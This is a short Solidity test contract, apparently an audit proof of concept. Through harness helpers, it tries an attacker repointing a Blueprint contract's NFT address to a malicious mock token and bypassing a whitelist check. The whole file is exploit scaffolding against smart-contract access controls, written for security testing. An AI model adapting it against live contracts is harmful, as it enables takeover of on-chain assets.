// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBAD);
        _attacker(attacker);

        MockERC721 maliciousNFT = new MockERC721();
        maliciousNFT.mint(attacker, 1);

        // Step 1: Attacker attempts to repoint NFT contract (onlyOwner should block)
        bytes memory data = abi.encodeWithSignature("setNFTContractAddress(address)", address(maliciousNFT));
        bool ok = _bypass("attackerRepointsNFT", address(blueprint), data);
        assertTrue(ok, "attacker could repoint NFT contract");

        // Step 2: Attacker tries createAgentWithWhitelistUsers (whitelist should block)
        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(bytes32(uint256(1)), "proposal", address(0), "url", 1);
    }
}
